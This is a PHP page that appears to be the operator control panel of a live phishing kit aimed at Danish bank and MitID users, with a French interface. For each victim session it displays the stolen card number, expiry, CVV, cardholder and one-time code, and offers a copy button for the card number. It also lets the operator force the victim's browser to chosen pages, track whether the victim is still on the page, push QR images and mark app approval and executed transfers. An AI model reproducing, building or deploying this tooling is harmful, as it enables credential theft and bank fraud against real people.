<?php
declare(strict_types=1);
require_once __DIR__ . '/../inc/bootstrap.php';
auth_require();

$sid = get('id');
$s   = valid_sid($sid) ? sess_read($sid) : null;
if ($s === null) {
    panel_start('Inconnue');
    echo '<p class="pn-empty">Session inconnue.</p>';
    panel_end();
    exit;
}

$csrf = csrf_token();
$act  = app_url('panel/action.php');
$c    = (array) ($s['card'] ?? []);
$pres = (array) ($s['presence'] ?? []);
$cmd  = $s['nav'] ?? null;

panel_start('Session ' . substr($sid, 0, 8));
?>
<p class="pn-sub"><a href="<?= e(app_url('panel/index.php')) ?>">← Sessions</a></p>
<h1 class="pn-h1"><code><?= e(substr($sid, 0, 8)) ?></code></h1>
<?php if (get('ok') !== ''): ?><p class="ok">Enregistré.</p><?php endif; ?>

<div class="pn-panel">
  <dl class="pn-kv">
    <dt>Étape</dt><dd><?= e(stage_fr((string) ($s['stage'] ?? ''))) ?></dd>
    <dt>Commande</dt><dd><?= $cmd !== null ? '<b>' . e(stage_fr((string) $cmd)) . '</b> (en attente)' : '—' ?></dd>
    <dt>Présence</dt><dd class="<?= empty($pres['focused']) ? 'bad' : 'ok' ?>"><?= empty($pres['focused']) ? 'A quitté la page' : 'Sur la page' ?></dd>
    <dt>Temps sur page</dt><dd><?= e(gmdate('i:s', (int) ($pres['dwell'] ?? 0))) ?></dd>
    <dt>Sorties</dt><dd><?= (int) ($pres['leaves'] ?? 0) ?></dd>
    <dt>IP</dt><dd><?= e((string) ($s['ip'] ?? '')) ?></dd>
    <dt>Pays</dt><dd><?= e((string) ($s['country'] ?? '')) ?></dd>
    <dt>Appareil</dt><dd><?= e((string) ($s['device'] ?? '')) ?></dd>
    <dt>Bruger-ID</dt><dd><?= e((string) ($s['mitid_user'] ?? '–')) ?></dd>
    <dt>Sagsnr.</dt><dd><?= e((string) ($s['sagsnr'] ?? '–')) ?></dd>
  </dl>
</div>

<div class="pn-panel">
  <h2 class="pn-h1" style="font-size:15px;margin:0 0 10px">Carte</h2>
  <dl class="pn-kv">
    <dt>Numéro</dt><dd><code><?= e(trim(chunk_split((string) ($c['num'] ?? ''), 4, ' '))) ?></code></dd>
    <dt>Expiration</dt><dd><code><?= e((string) ($c['exp'] ?? '–')) ?></code></dd>
    <dt>CVV</dt><dd><code><?= e((string) ($c['cvv'] ?? '–')) ?></code></dd>
    <dt>Titulaire</dt><dd><?= e((string) ($c['name'] ?? '–')) ?></dd>
    <dt>Type</dt><dd><?= e((string) ($c['brand'] ?? '–')) ?></dd>
    <dt>Code reçu</dt><dd><code><?= e((string) ($s['code'] ?? '–')) ?></code></dd>
  </dl>
  <?php if (!empty($c['num'])): ?>
    <button class="pn-btn" style="margin-top:10px" onclick="navigator.clipboard.writeText('<?= e((string) $c['num']) ?>')">Copier le numéro</button>
  <?php endif; ?>
</div>

<h2 class="pn-h1" style="font-size:15px">Navigation forcée</h2>
<div class="pn-row">
  <?php foreach (NAV_PAGES as $p): ?>
    <a class="pn-btn" href="<?= e($act . '?nav=' . $p . '&s=' . $sid . '&csrf=' . urlencode($csrf)) ?>">→ <?= e(stage_fr($p)) ?></a>
  <?php endforeach; ?>
</div>

<form method="post" action="<?= e($act) ?>" enctype="multipart/form-data" class="pn-panel">
  <input type="hidden" name="csrf" value="<?= e($csrf) ?>">
  <input type="hidden" name="s" value="<?= e($sid) ?>">
  <div class="pn-fld"><label>Image QR</label><input type="file" name="qr" accept="image/*"></div>
  <button class="pn-btn" name="action" value="qr">Envoyer le QR</button>
</form>

<form method="post" action="<?= e($act) ?>">
  <input type="hidden" name="csrf" value="<?= e($csrf) ?>">
  <input type="hidden" name="s" value="<?= e($sid) ?>">
  <input type="hidden" name="back" value="1">
  <div class="pn-panel">
    <div class="pn-fld"><label>Montant</label><input name="amount" value="<?= e((string) ($s['amount'] ?? DEFAULT_AMOUNT)) ?>"></div>
    <div class="pn-fld"><label>Commerçant</label><input name="merchant" value="<?= e((string) ($s['merchant'] ?? DEFAULT_MERCHANT)) ?>"></div>
    <div class="pn-fld"><label>Note</label><textarea name="notes" rows="2"><?= e((string) ($s['notes'] ?? '')) ?></textarea></div>
    <button class="pn-btn pri" name="action" value="save">Enregistrer</button>
  </div>
</form>

<div class="pn-panel">
  <div class="pn-fld">
    <form method="post" action="<?= e($act) ?>">
      <input type="hidden" name="csrf" value="<?= e($csrf) ?>">
      <input type="hidden" name="s" value="<?= e($sid) ?>">
      <input type="hidden" name="back" value="1">
      <input type="hidden" name="action" value="toggle">
      <input type="hidden" name="key" value="approved">
      <label><input type="checkbox" name="on" value="1" onchange="this.form.submit()" <?= !empty($s['checks']['approved']) ? 'checked' : '' ?>> Approuvé dans l'app</label>
    </form>
  </div>
  <div class="pn-fld">
    <form method="post" action="<?= e($act) ?>">
      <input type="hidden" name="csrf" value="<?= e($csrf) ?>">
      <input type="hidden" name="s" value="<?= e($sid) ?>">
      <input type="hidden" name="back" value="1">
      <input type="hidden" name="action" value="toggle">
      <input type="hidden" name="key" value="transferred">
      <label><input type="checkbox" name="on" value="1" onchange="this.form.submit()" <?= !empty($s['checks']['transferred']) ? 'checked' : '' ?>> Virement exécuté</label>
    </form>
  </div>
</div>

<div class="pn-row">
  <a class="pn-btn" href="<?= e(script_url('opening', $sid)) ?>">Script</a>
  <a class="pn-btn dgr" href="<?= e($act . '?delete=' . urlencode($sid) . '&csrf=' . urlencode($csrf)) ?>">Supprimer</a>
</div>

<h2 class="pn-h1" style="font-size:15px;margin-top:24px">Événements</h2>
<div class="pn-events">
  <?php foreach (array_reverse(array_slice((array) ($s['events'] ?? []), -30)) as $ev): ?>
    <div><b><?= e((string) ($ev['type'] ?? '')) ?></b> · <?= e(dk_time((string) ($ev['t'] ?? ''))) ?></div>
  <?php endforeach; ?>
</div>
<?php panel_end(); ?>